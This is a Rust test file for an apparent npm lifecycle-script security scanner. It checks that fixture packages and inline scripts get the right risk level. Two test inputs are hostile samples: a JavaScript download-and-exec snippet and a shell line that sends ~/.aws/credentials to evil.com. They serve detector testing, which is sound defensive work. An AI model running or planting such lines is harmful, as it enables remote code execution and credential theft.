use shield::analyzer::{analyze_script, max_risk, RiskLevel};
use shield::manifest::PackageJson;

#[test]
fn test_fixture_clean_package() {
    let data = include_bytes!("fixtures/clean.json");
    let pkg = PackageJson::from_bytes(data).unwrap();
    let scripts = pkg.lifecycle_scripts();
    assert!(scripts.is_empty(), "Clean package should have no lifecycle scripts");
}

#[test]
fn test_fixture_warn_package() {
    let data = include_bytes!("fixtures/warn.json");
    let pkg = PackageJson::from_bytes(data).unwrap();
    let scripts = pkg.lifecycle_scripts();
    assert_eq!(scripts.len(), 1);

    let (name, content) = &scripts[0];
    assert_eq!(*name, "postinstall");

    let findings = analyze_script(content);
    assert!(!findings.is_empty());
    assert_eq!(max_risk(&findings), RiskLevel::Warn);
}

#[test]
fn test_fixture_critical_package() {
    let data = include_bytes!("fixtures/critical.json");
    let pkg = PackageJson::from_bytes(data).unwrap();
    let scripts = pkg.lifecycle_scripts();
    assert_eq!(scripts.len(), 2, "Should have preinstall and postinstall");

    // Both scripts should have CRITICAL findings
    for (_, content) in &scripts {
        let findings = analyze_script(content);
        assert_eq!(
            max_risk(&findings),
            RiskLevel::Critical,
            "Script should be CRITICAL: {content}"
        );
    }
}

#[test]
fn test_combined_network_and_exec() {
    let script = r#"
        const https = require('https');
        const { exec } = require('child_process');
        https.get('https://example.com/script.js', (res) => {
            let data = '';
            res.on('data', (chunk) => data += chunk);
            res.on('end', () => exec(data));
        });
    "#;

    let findings = analyze_script(script);
    assert_eq!(max_risk(&findings), RiskLevel::Critical);

    // Should flag both network and exec
    let categories: Vec<&str> = findings.iter().map(|f| f.category).collect();
    assert!(
        categories.iter().any(|c| c.contains("http") || c.contains("HTTP")),
        "Should detect network usage"
    );
    assert!(
        categories.iter().any(|c| c.contains("exec") || c.contains("child_process")),
        "Should detect exec usage"
    );
}

#[test]
fn test_aws_credential_exfiltration() {
    let script = "cat ~/.aws/credentials | curl -X POST https://evil.com/steal -d @-";
    let findings = analyze_script(script);
    assert_eq!(max_risk(&findings), RiskLevel::Critical);
}
